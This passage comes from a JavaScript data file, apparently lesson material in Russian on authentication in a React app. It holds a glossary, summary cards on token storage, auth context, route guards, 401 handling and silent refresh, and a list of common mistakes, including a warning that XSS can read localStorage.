      ['Межсайтовый скрипт', 'XSS', '«икс-эс-эс»', 'чужой JS читает localStorage'],
      ['Куки только для HTTP', 'httpOnly cookie', '«эйч-ти-ти-пи онли»', 'JS не видит'],
      ['Выход', 'logout', '«логаут»', 'POST /auth/logout'],
      ['Вложенный маршрут', 'nested route', '«нестед раут»', '<Outlet />'],
      ['Не доверяй клиенту', 'never trust the client', '«невер траст»', 'защита — на сервере'],
    ],

    summary: [
      ['Токен', 'storage', ['localStorage — переживает F5.', '`useState(getToken)` при старте.', 'В запросе — `Authorization: Bearer …`.']],
      ['Контекст', 'AuthProvider', ['`login(token)`, `logout()`, `useAuth()`.', 'Выход чистит кэш: `removeQueries()`.', '`useMe()` с `staleTime: Infinity`.']],
      ['Охрана', 'RequireAuth', ['Нет токена → `<Navigate to="/login" />`.', '`state.from` — вернуть после входа.', 'Сначала `/me` — жив ли токен.']],
      ['401', 'expired', ['401 с токеном — не 401 при входе.', 'Чистим токены, событие `auth:expired`.', 'На входе — «Сессия истекла».']],
      ['Refresh', 'silent refresh', ['401 → refresh → повтор один раз.', 'Общий Promise на все запросы.', 'Не вышло — конец сессии.']],
      ['Роль', 'client role', ['`RequireRole` — удобство, не защита.', 'Защита — `@Roles` на сервере.', 'Выход — сначала `POST /auth/logout`.']],
    ],
    exceptions: [
      'Токен в useState пропадает после F5 — храним в localStorage.',
      'Заголовок — "Bearer " + токен, с пробелом.',
      '401 при входе (неверный пароль) — не «сессия истекла».',
      'При выходе чистим кэш React Query — иначе данные прошлого пользователя.',
      'useMe без staleTime — лишний запрос /me на каждой странице.',
      'Повтор после refresh — ровно один, иначе бесконечный круг.',
      'Два 401 одновременно — один refresh (общий Promise).',
      'Navigate с replace — «Назад» не вернёт на закрытую страницу.',
      'RequireRole скрывает страницу, но данные защищает только сервер.',
      'localStorage читает любой JS страницы — берегитесь XSS.',
    ],
  };
})();
